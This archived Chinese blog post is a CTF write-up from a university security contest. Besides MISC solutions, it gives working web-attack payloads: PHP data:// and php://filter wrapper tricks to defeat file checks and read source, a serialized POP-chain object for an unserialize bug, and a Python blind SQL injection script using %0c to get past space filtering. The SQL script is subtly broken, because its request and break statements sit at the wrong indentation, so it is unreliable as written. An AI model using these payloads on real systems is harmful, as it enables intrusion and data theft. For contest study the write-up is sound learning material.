---
title: 第一届山城杯大学生网络安全技能联赛CTF赛
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2023/05/28/%E7%AC%AC%E4%B8%80%E5%B1%8A%E5%B1%B1%E5%9F%8E%E6%9D%AF%E5%A4%A7%E5%AD%A6%E7%94%9F%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E6%8A%80%E8%83%BD%E8%81%94%E8%B5%9Bctf%E8%B5%9B
published_at: '2023-05-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 侥幸拿了第一，感觉题目就是新生赛难度，没啥难的，难受的就是线下打的时候是断网的，而且只有三个小时。 MISC …
license: 版权归原作者所有
content_hash: sha256:a4c383bfdffdb56d13b0b9c0091d4f087e73b9a7c36e1721d35b20091839ae1d
---

> **原文标题**：第一届山城杯大学生网络安全技能联赛CTF赛
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2023/05/28/%E7%AC%AC%E4%B8%80%E5%B1%8A%E5%B1%B1%E5%9F%8E%E6%9D%AF%E5%A4%A7%E5%AD%A6%E7%94%9F%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E6%8A%80%E8%83%BD%E8%81%94%E8%B5%9Bctf%E8%B5%9B>
> **发布日期**：2023-05-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

侥幸拿了第一，感觉题目就是新生赛难度，没啥难的，难受的就是线下打的时候是断网的，而且只有三个小时。

# **MISC**

## 签到

010 editor打开就是flag

## 流量

导出所有http文件，找到666.zip，解压后得到1.txt，2.txt，3.txt，4.txt，5.txt，6.txt

```
cat *> flag.txt
```

保存到一个文件里，然后010editor打开，很明显是一个png文件，改后缀打开是一个二维码，扫了就是flag

![](./images/02.webp)

## 电台情歌

![](./images/03.webp)

提取出来得到：

```
316639323362393(9,-2,3)233386436343062623864616437(3,-1,9)613263343338626433
```

去掉负的就是

```
316639323362393233386436343062623864616437613263343338626433
```

![](./images/04.webp)

hex解码一下得到1f923b9238d640bb8dad7a2c438bd3，包上flag{}就是flag

# WEB

## **two**

```
 <?php

highlight_file(__FILE__);
error_reporting(0);
include("ans.php");

if(isset($_GET["one"]) && isset($_GET["two"]) && isset($_POST["three"]))
{
    $one = $_GET["one"];
    $two = $_GET["two"];

    $three = $_POST["three"];
    if(!empty($one) && !empty($two) && !empty($three))
    {
        if(file_get_contents($two) === "g00dJ0b" and file_get_contents($three) ===  "onTh1s")
        {
            echo "bypass";
            var_dump($one);
            include($one);
        }
    }
    else
        die("Insufficient Parameters");
}
```

先data伪协议绕过file_get_contents($two) === “g00dJ0b”与file_get_contents($three) === “onTh1s”，然后file协议读取flag即可

```
?two=data://text/plain;base64,ZzAwZEowYg==&one=php://filter/read=convert.base64-encode/resource=ans.php
POST three=data://text/plain;base64,b25UaDFz&one=
```

## **php**

```
<?php
error_reporting(0);
highlight_file(__FILE__);
$from = $_GET['from'];
$to = $_GET['to'];
if(!isset($from) or !isset($to) or stripos($from, "flag")!=FALSE)
{
$from = "behind.php";
}
include($from);// read flag.php
if(isset($to))
{
$a = unserialize($to);
$a->sayTheFlag();
}
```

发现直接通过include()不可能直接读取到flag.php，所以我们读一下behind.php

```
?from=php://filter/read=convert.base64-encode/resource=behind.php
&to=123
```

base64解码一下：

```
<?php
error_reporting(0);
class Test
{
public $notthis;
public $variable;
public function __call($t1, $t2)
{
print($this->notthis);
}
}
class NoUse
{
public $notthis;
public $class;
public function __toString()
{
return file_get_contents($this->notthis);
}
}
?>
```

很简单的pop:

```
<?php
error_reporting(0);
class Test
{
public $notthis;
public $variable;
}
class NoUse
{
public $notthis;
public $class;
}
$a = new Test;
$b = new NoUse;
$b->notthis = 'flag.php';
$a->notthis = $b;
echo serialize($a);
#O:4:"Test":2:{s:7:"notthis";O:5:"NoUse":2:
{s:7:"notthis";s:8:"flag.php";s:5:"class";N;}s:8:"variable";N;}
?>
```

```
?from=behind.php
&to=O:4:"Test":2:{s:7:"notthis";O:5:"NoUse":2:
{s:7:"notthis";s:8:"flag.php";s:5:"class";N;}s:8:"variable";N;}
```

源码里就是flag

## SQL

用%0c替换空格，用or盲注即可

```
import requests
import string
flag=''
url='http://192.168.10.165:58003/?id='
for i in range(1,50):
    for j in range(40,127):
        #print(1)
        #payload="0'%0cor%0c(substr(database(),{},1)='{}')".format(i,a)
        #print(a)
        payload="0'%0cor%0cif((ascii(substr((select%0cF1ag%0cfrom%0cTheFl4g),{},1))={}),1,0)%0c".format(i,j)
        payload=payload+"%23"
    res=requests.get(url=url+payload)
    if "Zhangsan" in res.text:
        flag+=chr(j)
        print(flag)
        break

print(flag)
```
